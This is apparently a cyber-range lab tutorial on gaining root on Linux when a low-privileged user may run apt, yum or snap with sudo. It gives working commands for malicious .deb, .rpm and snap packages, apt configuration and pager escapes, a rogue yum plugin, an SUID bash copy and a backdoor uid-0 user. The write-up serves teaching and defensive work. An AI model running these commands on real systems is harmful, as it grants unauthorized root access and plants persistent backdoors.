## **INTRODUCTION**

Package managers are run with root permissions on linux distributions to install, update or remove software/packages. In certain cases the user should not be a root/admin user but has been assigned **sudo** permissions to run the package manager only for package management purposes.

We'll look at how this permission can be abused to gain root access to the machine via a root shell.

## **LAB ACCESS GUIDELINES**

To support the completion of this scenario, you are provided with the VMs listed below.

Browser-based access is provided via the ssh service for web shell.

|**VM**|**IP**|**Username**|**Password**|
|---|---|---|---|
|ubuntu_server|192.168.125.10|low-priv-user|privesc|
|centos_server|192.168.125.20|low-priv-user|privesc002|

For VPN access steps see the Rules section.

## **PACKAGE MANAGERS**

For Debian-based Linux distributions we have several package managers:

- apt/apt-get
    
- dpkg
    
- aptitude
    
- synaptic
    

From the list, APT (Advanced Packaging Tool) is the most commonly used. Synaptic is a GUI application that supports features similar to CLI tools.

Packages are usually in .deb files.

For RedHat-based distributions we have: yum (Yellowdog Updater, Modified), rpm & dnf.

Packages are usually .rpm files.

There's another package manager called snap that supports all major Linux distros and it works on both Debian and RedHat-based distros.

In this tutorial, we're taking the position of a low-privileged user that only has permission to run one of the above package managers as sudo.

## **Exploitation: DEB**

Here we have an Ubuntu server whose user has permission to run apt with sudo.

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/3b79c3f3_privesc-1.png)

### Method 1: Creating a Malicious Debian Package

The low-privileged user can create a Debian package that contains commands to escalate the privileges.

To start off we'll create a directory called `exploit` then create a shell script that runs the `whoami` command. The output will be saved in the folder.

```

mkdir exploit
echo '#!/bin/bash' > exploit/exploit.sh
echo whoami >> exploit/exploit.sh
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/3c5ceef7_privesc-2.png)

With that ready we'll use a tool called fpm (Effing Package Management) to build a Debian package that will execute the script we have just created.

To create the Debian package we'll run the fpm command below:

```

fpm -n exploit -s dir -t deb --before-install ./exploit/exploit.sh ./exploit
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/ca1d3434_privesc-3.png)

Next, we install the package via apt using the command below:

```

sudo apt install ./exploit_1.0_amd64.deb
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/85fe256e_privesc-4.png)

As illustrated above, we see the command gets executed as root, meaning we can now run any command as root. From there you can use different strategies to get a root shell like adding ssh keys to the root user or getting a reverse shell.

For our case, we'll change the `whoami` command to `bash` in the `exploit.sh` script. However, we will create a new Debian package, but specify a new version to upgrade the existing one we installed.

```

fpm -n exploit -s dir -t deb -v 1.1 --before-install ./exploit/exploit.sh ./exploit
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/5adf65eb_privesc-5.png)

We've successfully acquired an interactive shell as root. This also applies to apt-get and dpkg.

### Method 2: APT Configuration Options

APT is a high-level command line interface for the package management system. This means it serves as a front-end interface for the more low-level `dpkg` package manager. When apt calls dpkg you can specify shell commands to run before (Pre-Invoke) or after (Post-Invoke) the invocation happens.

The above can be configured using configuration files stored in `/etc/apt/apt.conf.d`. However, in the case where you are trying to escalate privileges, the low-privileged user may not be assigned the permission to create files in that directory.

APT supports specifying these configurations on the command line by using the `-o` option. Using this we can run the following commands to get a root shell.

> Some of the commands in this section may not be possible to execute due to lack of an Internet connectivity in the lab environment.

```

sudo apt update -o APT::Update::Pre-Invoke::="/bin/bash"
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/05c340a0_privesc-6.png)

```

sudo apt update -o APT::Update::Post-Invoke::="/bin/bash"
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/d02c7390_privesc-7.png)

Since apt interacts with dpkg, there are configuration options similar to dpkg's that allow us to run commands before or after package installation, but unlike dpkg, these configurations won't directly grant us a root shell.

We can't pass dpkg configurations directly to apt's command line options therefore we need to use a configuration file. APT allows us to specify a configuration file to use in addition to the default configuration via the command line option `-c`.

Let's create a malicious config file and deploy it:

```

echo 'Dpkg::Pre-Invoke {"/bin/bash"}' > badconfig
sudo apt install -c badconfig netcat
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/d57a6a79_privesc-8.png)

For the above to work, the package you choose should not be presently installed on the system.

The techniques here also work with apt-get.

### Method 3: Invoking the Default Pager

When viewing changelog, apt/apt-get will display it using sensible-pager which is usually set to `less` by default. This means that apt will run `less`: and because less will also be running as root we can get a root shell from it.

When viewing changelogs, apt and apt-get use the **sensible-pager** program, which often defaults to `less`. This means that apt will use less to display the changelog and we will exploit this to gain a root shell.

Run the first command then when in the pager interface, run the second command. This also works with apt-get.

```

sudo apt changelog apt
!/bin/bash
```

## **Exploitation: RPM**

Here we have a Centos 7 server. Similar to above section we start with a low privileged user that can run `yum` as sudo.

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/4e4f2550_privesc-9.png)

### Method 1: Creating a Malicious rpm Package

Using the same technique as earlier we'll create a malicious rpm package using fpm. We'll use the ubuntu machine to create the package then transfer it to the centos server. In this case dropping into a shell doesn't work, we therefore need to run a command that will give us shell access differently. I will create an

suid bash binary that will give us root access.

We'll create the exploit folder and exploit.sh script inside of /tmp. Then put the following command in the script:

```

cd /tmp
mkdir exploit
echo '#!/bin/bash' > exploit/exploit.sh
echo 'cp /bin/bash /tmp/bash' >> exploit/exploit.sh
echo 'chmod +xs /tmp/bash' >> exploit/exploit.sh
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/3c5ceef7_privesc-2.png)

Now we'll create the malicious rpm package using a similar command to the Debian package.

```

fpm -n exploit -s dir -t rpm --before-install ./exploit/exploit.sh ./exploit
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/abcea0bf_privesc-11.png)

We can then transfer it to the Centos server by launching a python http server and downloading it.

Navigate to the Ubuntu server and run:

```

python3 -m http.server
```

Navigate back to the Centos server:

```

wget http://192.168.125.10:8000/exploit-1.0-1.x86_64.rpm
```

Once successfully downloaded we will install the package and the included script will be executed to create our suid bash binary.

```

sudo yum localinstall -y exploit-1.0-1.x86_64.rpm
/tmp/bash -p
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/b720fea2_privesc-12.png)

We have successfully gained a root shell.

### Method 2: Loading a Custom Plugin

Yum provides plugins that extend and enhance its operations. Certain plugins are installed by default. Yum always informs you which plugins, if any, are loaded and active whenever you call any yum command.

As shown below, when we run the `yum update` command we can see the loaded plugin.

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/3379c011_privesc-17.png)

From yum man page:

A plugin is a Python ".py" file which is installed in one of the directories specified by the `pluginpath` option in yum.conf. For a plugin to work, the following conditions must be met:

1. The plugin module file must be installed in the plugin path as just described.
    
2. The global plugins option in /etc/yum.conf must be set to '1'.
    
3. A configuration file for the plugin must exist in `/etc/yum/pluginconf.d/<plugin_name>.conf` and the enabled setting in this file must set to '1'.
    

The minimal content for such a configuration file is:

```

        [main]
        enabled = 1
```

From yum.conf man page, there are several plugin configurations that can be set:

- **plugins** - Either `0` or `1` . Global switch to enable or disable yum plugins. Default is `0` (plugins disabled). See the PLUGINS section of the yum(8) man for more information on installing yum plugins.
    
- **pluginpath** - A list of directories where yum should look for plugin modules. Default is `/usr/share/yum-plugins` and `/usr/lib/yum-plugins`.
    
- **pluginconfpath** - A list of directories where yum should look for plugin configuration files. Default is `/etc/yum/pluginconf.d` .
    

Using this information we can look at yum.conf on our centos server.

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/3ef8553c_privesc-18.png)

We see that plugins are currently enabled, but there's no entry for the other options meaning the default options apply. We can confirm this by seeing the fastestmirror plugin file and configuration.

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/76981270_privesc-19.png)

Now we are ready to perform the exploit. Since as a low-privileged user we cannot write the default plugin directories, we need to use a configuration file that specifies directories we have permission to write.

Fortunately, yum allows us to specify a configuration file via the command line using the `-c` option. Let's create a configuration file called `custom_yum.conf` with the contents below:

```

cd /tmp
cat >custom_yum.conf<<EOF
[main]
plugins=1
pluginpath=/tmp/badplugin
pluginconfpath=/tmp/badplugin
EOF
```

Next, let's create the plugin configuration file, but put it in the badplugin folder:

```

mkdir badplugin
cat >badplugin/badplugin.conf<<EOF
[main]
enabled=1
EOF
```

We can now create the plugin itself:

```

cat >badplugin/badplugin.py<<EOF
import os
from yum.plugins import PluginYumExit, TYPE_CORE, TYPE_INTERACTIVE, API_VERSION
requires_api_version=API_VERSION
def init_hook(conduit):
  os.execl('/bin/bash','/bin/bash')
EOF
```

Finally, we can execute the plugin with the command below and get a root shell:

```

sudo yum -c custom_yum.conf
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/f091e543_privesc-20.png)

## **Exploitation: Snap**

As snap works on all major distros, I'll be showcasing this on our ubuntu server. The low privileged user has the ability to run snap with sudo permissions.

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/a9e5a4d8_privesc-16.png)

### Creating a Malicious Snap Package

Creation of a malicious snap package can be achieved in 2 ways: using the fpm command which we've already used and using snapcraft.

The idea behind the creation of the package is the same, when creating a snap package you can specify hooks.

According to the documentation, a hook is an executable file that runs within a snap’s confined environment when a certain action occurs.

> One of the hooks that is supported by snap is called **install** hook.

According to the documentation, the **install** hook is called upon initial install only, i.e. it’s not called on subsequent refreshes.

> The hook is executed before starting snap services (if it has any) and before the configure hook. The install hook is the place for one-time actions, such as an early initialization of a resource when installed for the first time.

We can create this `install` hook as a shell script that will execute our malicious command when we try to install the package.

**1. Snapcraft**

Let's setup our environment:

```

mkdir exploit
cd exploit
snapcraft init
```

The snapcraft init command creates a `snap` directory and the file `snapcraft.yaml` inside it. Next change into the snap directory then create a `hooks` directory and `install` file inside.

```

cd snap
mkdir hooks
touch hooks/install
```

Now we will put our malicious commands in the install file and make it an executable bash script. Since our goal is to obtain a root shell, we will use another technique of adding a new user with uid 0 to give us root privileges. You can also use a reverse shell command:

```

#!/bin/bash
/usr/sbin/useradd -p $(openssl passwd -1 password123) -u 0 -o -s /bin/bash -m pwned
```

Don't forget to make the script executable.

```

chmod +x hooks/install
```

Now let's edit the snapcraft.yaml file, we'll change the default name, summary and description and also delete the base entry:

```

name: exploit # you probably want to 'snapcraft register <name>'
version: '0.1' # just for humans, typically '1.2+git' or '1.3.2'
summary: privesc exploit
description: |
  privesc exploit

  grade: devel # must be 'stable' to release into candidate/stable channels
  confinement: devmode # use 'strict' once you have the right plugs and slots

  parts:
    my-part:
        # See 'snapcraft plugins'
            plugin: nil
```

Let's move back into the `exploit` directory and then run the `snapcraft` command to create the package then install it.

```

sudo snap install --dangerous --devmode exploit_0.1_amd64.snap
```

Once installed we see our user has been added and we can switch user and get the root shell.

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/1c1e1cf1_privesc-13.png)

**2. fpm**

Using fpm we'll use the exact same file structure but change the `snap` directory name to `meta` .

```

fpm -n exploit -s dir -t snap -a all meta
```

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/2591381e_privesc-14.png)

When we install it we see that our new user has been added and we can obtain a root shell by switching to that user, same way as earlier.

![](https://cdn.cyberranges.com/public/user/610d49c873fe0c0007a989f7/32351d50_privesc-15.png)

## **CONCLUSION**

Given the existence of various privilege escalation techniques through package managers, completely securing this permission becomes difficult. Therefore, only grant this permission with a clear understanding of these risks.

Throughout this tutorial, the fpm package has proven to be a valuable tool. It allows for the quick creation of packages tailored to our specific needs.

There are some techniques I haven't fully explored like using **rpm**, feel free to try them out.

## **REFERENCES**

- https://github.com/jordansissel/fpm/
    
- http://manpages.ubuntu.com/manpages/focal/en/man8/apt.8.html
    
- http://manpages.ubuntu.com/manpages/focal/man5/apt.conf.5.html
    
- https://gtfobins.github.io/gtfobins/apt/
    
- https://gtfobins.github.io/gtfobins/yum/
    
- https://gtfobins.github.io/gtfobins/snap/
    
- https://snapcraft.io/docs/supported-snap-hooks
    
- https://0xdf.gitlab.io/2021/07/24/htb-armageddon.html
    
- https://youtu.be/8ikdbyOQsLg